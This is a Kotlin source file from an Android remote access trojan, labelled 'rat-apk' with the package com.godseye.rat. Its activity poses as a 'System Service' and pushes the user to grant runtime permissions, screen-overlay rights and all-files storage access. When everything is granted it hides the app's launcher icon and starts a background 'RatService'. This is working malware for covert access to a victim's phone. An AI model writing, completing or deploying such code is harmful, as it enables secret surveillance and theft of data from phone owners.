// language: Kotlin, file: PermActivity.kt, target: Android (rat-apk)
package com.godseye.rat

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.view.ViewGroup
import android.widget.Button
import android.widget.LinearLayout
import android.widget.RelativeLayout
import android.widget.TextView

class PermActivity : Activity() {

    private val componentName: ComponentName
        get() = ComponentName(this, PermActivity::class.java)

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        if (PermissionGate.hasAll(this)) {
            hideLauncherIcon()
            startRatService()
            finish()
            return
        }
        showUi()
    }

    override fun onResume() {
        super.onResume()
        if (PermissionGate.hasAll(this)) {
            hideLauncherIcon()
            startRatService()
            finish()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (PermissionGate.hasAll(this)) {
            hideLauncherIcon()
            startRatService()
            finish()
        } else {
            showUi()
        }
    }

    private fun startRatService() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(i)
        } else {
            startService(i)
        }
    }

    private fun hideLauncherIcon() {
        try {
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (_: Throwable) {}
    }

    private fun showUi() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(40, 60, 40, 60)
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT) }
        }

        card.addView(TextView(this).apply {
            text = "System Service"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 20f
            letterSpacing = 0.1f
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 24)
        })

        card.addView(TextView(this).apply {
            text = "Additional permissions required for full functionality."
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 13f
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 32)
        })

        val missing = PermissionGate.missing(this)
        if (missing.isNotEmpty()) {
            val btnPerms = Button(this).apply {
                text = "GRANT PERMISSIONS"
                setTextColor(Color.parseColor("#050805"))
                setBackgroundColor(Color.parseColor("#00ff41"))
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, 110
                ).apply { bottomMargin = 16 }
            }
            card.addView(btnPerms)
            btnPerms.setOnClickListener {
                requestPermissions(missing, 42)
            }
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) {
            val btnOverlay = Button(this).apply {
                text = "ENABLE OVERLAY"
                setTextColor(Color.parseColor("#050805"))
                setBackgroundColor(Color.parseColor("#00aa41"))
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, 110
                ).apply { bottomMargin = 16 }
            }
            card.addView(btnOverlay)
            btnOverlay.setOnClickListener {
                startActivity(Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")
                ))
            }
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R &&
            !android.os.Environment.isExternalStorageManager()) {
            val btnStorage = Button(this).apply {
                text = "ENABLE ALL-FILES ACCESS"
                setTextColor(Color.parseColor("#050805"))
                setBackgroundColor(Color.parseColor("#008841"))
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, 110
                )
            }
            card.addView(btnStorage)
            btnStorage.setOnClickListener {
                startActivity(Intent(
                    Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName")
                ))
            }
        }

        root.addView(card)
        setContentView(root)
    }
}